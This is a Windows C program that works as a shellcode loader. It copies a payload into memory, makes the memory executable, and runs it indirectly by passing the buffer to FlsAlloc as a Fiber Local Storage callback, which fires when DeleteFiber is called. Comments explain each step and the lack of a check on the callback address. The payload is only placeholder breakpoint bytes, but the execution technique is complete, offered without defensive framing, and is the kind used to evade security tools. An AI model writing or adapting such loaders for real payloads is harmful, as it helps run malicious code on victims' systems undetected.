#include <windows.h>
#include <stdio.h>

unsigned char payload[] = { 0xcc, 0xcc, 0xcc, 0xcc };

int main() {
    LPVOID lpBuf     = NULL;
    LPVOID mainFiber = NULL;
    LPVOID dummyFiber = NULL;
    DWORD  oldProt   = 0;
    DWORD  flsIndex  = 0;

    // alloc RW write payload flip to RX  same pattern as before
    lpBuf = VirtualAlloc(NULL, sizeof(payload), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!lpBuf) {
        printf("VirtualAlloc failed: %d\n", GetLastError());
        return 1;
    }

    memcpy(lpBuf, payload, sizeof(payload));
    VirtualProtect(lpBuf, sizeof(payload), PAGE_EXECUTE_READ, &oldProt);

    // must convert to fiber before FlsAlloc works in a fiber context same reason as before
    mainFiber = ConvertThreadToFiber(NULL);
    if (!mainFiber) {
        printf("ConvertThreadToFiber failed: %d\n", GetLastError());
        return 1;
    }

    // FlsAlloc registers a callback that fires when any fiber with this slot is deleted
    // we pass shellcode address directly as the callback windows doesnt verify its a legit function
    flsIndex = FlsAlloc((PFLS_CALLBACK_FUNCTION)lpBuf);
    if (flsIndex == FLS_OUT_OF_INDEXES) {
        printf("FlsAlloc failed: %d\n", GetLastError());
        return 1;
    }

    // create a dummy fiber just to be the thing we delete it needs to exist so DeleteFiber fires
    // the entry point here doesnt matter we never SwitchToFiber into it
    dummyFiber = CreateFiber(0, (LPFIBER_START_ROUTINE)mainFiber, NULL);
    if (!dummyFiber) {
        printf("CreateFiber failed: %d\n", GetLastError());
        return 1;
    }

    // set an FLS value on the dummy fiber this is what gets passed to callback as lpFlsData (RCX)
    // without this the callback may not fire on some windows versions
    FlsSetValue(flsIndex, (PVOID)0x1);

    // THIS triggers it DeleteFiber internally calls FlsFree which walks the FLS callback array
    // finds your shellcode address at flsIndex slot -> calls it -> RIP = shellcode
    DeleteFiber(dummyFiber);

    printf("returned after FLS callback\n");
    FlsFree(flsIndex);
    VirtualFree(lpBuf, 0, MEM_RELEASE);
    return 0;
}
